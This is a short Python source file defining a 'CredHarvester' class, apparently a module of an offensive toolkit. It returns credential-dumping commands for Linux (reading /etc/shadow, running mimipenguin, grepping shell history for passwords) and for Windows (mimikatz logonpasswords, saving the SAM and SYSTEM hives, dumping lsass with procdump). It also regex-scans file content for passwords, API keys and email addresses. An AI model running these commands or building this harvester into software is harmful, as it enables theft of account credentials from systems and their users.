import re
from utils.logger import log_info, log_error, log_warning

class CredHarvester:
    def __init__(self, platform="linux"):
        self.platform = platform

    def generate_dump_cmd(self, technique="shadow"):
        if self.platform == "linux":
            if technique == "shadow":
                return "cat /etc/shadow"
            elif technique == "mimipenguin":
                return "./mimipenguin.sh" # Assumed uploaded
            elif technique == "history":
                return "cat ~/.bash_history | grep -i pass"
        elif self.platform == "windows":
            if technique == "mimikatz":
                return "./mimikatz.exe \"privilege::debug\" \"sekurlsa::logonpasswords\" \"exit\""
            elif technique == "sam":
                return "reg save HKLM\\SAM sam.save && reg save HKLM\\SYSTEM system.save"
            elif technique == "lsass":
                return "procdump.exe -ma lsass.exe lsass.dmp"
        
        return ""

    def regex_scan_file(self, content):
        # Scan file content for credentials using regex patterns
        # Simplified patterns for demo
        patterns = {
            "Generic Password": r"password\s*=\s*['\"]([^'\"]+)['\"]",
            "API Key": r"[a-zA-Z0-9]{32}",
            "Email": r"[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}"
        }
        
        findings = []
        for name, pattern in patterns.items():
            matches = re.findall(pattern, content, re.IGNORECASE)
            for m in matches:
                findings.append(f"{name}: {m}")
        
        return findings
